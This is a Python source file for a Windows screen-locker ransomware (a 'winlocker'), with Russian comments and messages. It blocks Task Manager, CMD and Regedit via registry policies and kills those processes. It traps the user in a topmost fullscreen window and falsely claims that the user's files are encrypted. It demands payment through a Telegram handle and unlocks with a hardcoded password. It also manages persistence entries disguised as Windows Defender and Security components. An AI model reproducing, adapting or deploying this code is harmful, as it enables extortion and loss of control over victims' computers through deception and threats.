"""
winlock_gui.py — fullscreen winlocker на tkinter.
Пароль: 7282926728
F9/F10 → «Ты кого наебать пытаешься?»
Блокирует Task Manager / CMD / Regedit через реестр.
При разблокировке удаляет только pdr.exe persistence (wissUnlock остаётся — защита от отката).
"""
import os
import sys
import ctypes
import winreg
import subprocess
import tkinter as tk
from tkinter import font as tkfont
from pathlib import Path

PASSWORD = "7282926728"
OLD_WALL_FILE = Path(os.getenv("TEMP", "C:\\")) / "pdr_old_wall.txt"

_DISABLE_KEYS = {
    r"Software\Microsoft\Windows\CurrentVersion\Policies\System": {
        "DisableTaskMgr": 1,
        "DisableRegistryTools": 1,
        "DisableCMD": 1,
    },
    r"Software\Policies\Microsoft\Windows\System": {
        "DisableTaskMgr": 1,
    },
}

def disable_tools():
    for key_path, values in _DISABLE_KEYS.items():
        try:
            with winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path) as k:
                for name, val in values.items():
                    winreg.SetValueEx(k, name, 0, winreg.REG_DWORD, val)
        except Exception:
            pass
    for proc in ("taskmgr.exe", "cmd.exe", "powershell.exe", "regedit.exe"):
        os.system(f"taskkill /f /im {proc} >nul 2>&1")

def enable_tools():
    for key_path, values in _DISABLE_KEYS.items():
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as k:
                for name in values:
                    try:
                        winreg.DeleteValue(k, name)
                    except FileNotFoundError:
                        pass
        except Exception:
            pass

def remove_persistence():
    """удаляет только pdr.exe persistence, wissUnlock остаётся (защита от отката)"""
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                            r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_SET_VALUE) as k:
            for name in ("WindowsDefenderUpdate", "Windows Logon Helper", "WindowsSecurity"):
                try:
                    winreg.DeleteValue(k, name)
                except FileNotFoundError:
                    pass
    except Exception:
        pass
    try:
        subprocess.run('schtasks /Delete /TN "WindowsDefenderUpdate" /F',
                       shell=True, capture_output=True, timeout=10,
                       creationflags=0x08000000)
        subprocess.run('schtasks /Delete /TN "WindowsUpdateTask" /F',
                       shell=True, capture_output=True, timeout=10,
                       creationflags=0x08000000)
    except Exception:
        pass
    for p in (
        Path(os.getenv("APPDATA", "")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup" / "WindowsSecurity.exe",
        Path(os.getenv("APPDATA", "")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup" / "WindowsSecurity.lnk",
    ):
        try:
            if p.exists():
                p.unlink()
        except Exception:
            pass
    try:
        ps = (
            'Get-WmiObject -Namespace root\\subscription -Class __EventFilter '
            '-Filter "Name=\'PDRFilter\'" | Remove-WmiObject; '
            'Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer '
            '-Filter "Name=\'PDRConsumer\'" | Remove-WmiObject'
        )
        subprocess.run(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps],
                       capture_output=True, timeout=15, creationflags=0x08000000)
    except Exception:
        pass
    try:
        marker = Path(os.getenv("LOCALAPPDATA", "")) / ".pdr_done"
        if marker.exists():
            marker.unlink()
    except Exception:
        pass

class Winlocker:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("PDR LOCK")
        self.root.configure(bg="black")
        self.root.overrideredirect(True)
        self.root.geometry(f"{self.root.winfo_screenwidth()}x{self.root.winfo_screenheight()}+0+0")
        self.root.attributes("-topmost", True)
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)

        self.root.bind("<Alt-F4>", lambda e: "break")
        self.root.bind("<F9>", self._taunt)
        self.root.bind("<F10>", self._taunt)
        self.root.bind("<Control-Escape>", lambda e: "break")
        self.root.bind("<Control-Shift-Escape>", lambda e: "break")
        self.root.bind("<Escape>", lambda e: "break")
        self.root.bind("<Return>", lambda e: self._check_password())

        self._build_ui()
        self.root.after(3000, self._keep_top)

    def _build_ui(self):
        frame = tk.Frame(self.root, bg="black")
        frame.pack(expand=True, fill="both")

        title_font = tkfont.Font(family="Consolas", size=42, weight="bold")
        body_font  = tkfont.Font(family="Consolas", size=18)
        small_font = tkfont.Font(family="Consolas", size=14)

        tk.Label(frame, text="⚠ YOUR FILES ARE ENCRYPTED ⚠",
                 fg="#ff2222", bg="black", font=title_font).pack(pady=(80, 30))

        msg = (
            "Все ваши документы, фото, базы данных и файлы\n"
            "зашифрованы алгоритмом AES-256-GCM.\n\n"
            "Единственный способ восстановить файлы —\n"
            "ввести пароль разблокировки ниже.\n\n"
            "Попытки закрыть окно, убить процесс,\n"
            "открыть диспетчер задач или перезагрузиться\n"
            "приведут к безвозвратной потере данных.\n\n"
            "💰 Оплата и расшифровка: @poccu52 (Telegram)\n\n"
            "Введите пароль:"
        )
        tk.Label(frame, text=msg, fg="#cccccc", bg="black",
                 font=body_font, justify="center").pack(pady=20)

        self.entry = tk.Entry(frame, show="*", font=body_font,
                              bg="#111111", fg="#00ff00",
                              insertbackground="#00ff00",
                              justify="center", width=30)
        self.entry.pack(pady=20, ipady=8)
        self.entry.focus_force()
        self.entry.bind("<Return>", lambda e: self._check_password())

        tk.Button(frame, text="РАЗБЛОКИРОВАТЬ",
                  font=body_font, bg="#222222", fg="#ffffff",
                  activebackground="#444444",
                  command=self._check_password).pack(pady=10, ipadx=20, ipady=6)

        tk.Button(frame, text="💰 ОПЛАТИТЬ — @poccu52",
                  font=body_font, bg="#0066cc", fg="#ffffff",
                  activebackground="#004c99",
                  command=lambda: __import__('webbrowser').open_new("https://t.me/poccu52")
                  ).pack(pady=10, ipadx=20, ipady=6)

        self.status = tk.Label(frame, text="", fg="#ffaa00", bg="black", font=small_font)
        self.status.pack(pady=10)

        tk.Label(frame, text="HWID: " + self._hwid(),
                 fg="#555555", bg="black", font=small_font).pack(side="bottom", pady=20)

    def _hwid(self) -> str:
        try:
            import socket
            return socket.gethostname()
        except Exception:
            return "UNKNOWN"

    def _taunt(self, event=None):
        self.status.config(text="Ты кого наебать пытаешься?", fg="#ff2222")
        self.root.after(3000, lambda: self.status.config(text="", fg="#ffaa00"))
        return "break"

    def _check_password(self):
        if getattr(self, "_unlocking", False):
            return
        val = self.entry.get().strip()
        if val == PASSWORD:
            self._unlocking = True
            self.status.config(text="✅ Пароль верный. Разблокировка...", fg="#00ff00")
            self.root.after(1500, self._unlock)
        else:
            self.status.config(text="❌ Неверный пароль", fg="#ff2222")
            self.entry.delete(0, "end")

    def _unlock(self):
        enable_tools()
        remove_persistence()
        try:
            if OLD_WALL_FILE.exists():
                old = OLD_WALL_FILE.read_text(encoding="utf-8").strip()
                if old and Path(old).exists():
                    ctypes.windll.user32.SystemParametersInfoW(20, 0, old, 3)
                OLD_WALL_FILE.unlink(missing_ok=True)
        except Exception:
            pass
        try:
            self.root.destroy()
        except Exception:
            pass
        os._exit(0)

    def _keep_top(self):
        try:
            self.root.attributes("-topmost", True)
            self.root.lift()
        except Exception:
            pass
        self.root.after(3000, self._keep_top)

    def run(self):
        disable_tools()
        self.root.mainloop()

def run():
    try:
        Winlocker().run()
    except Exception:
        pass
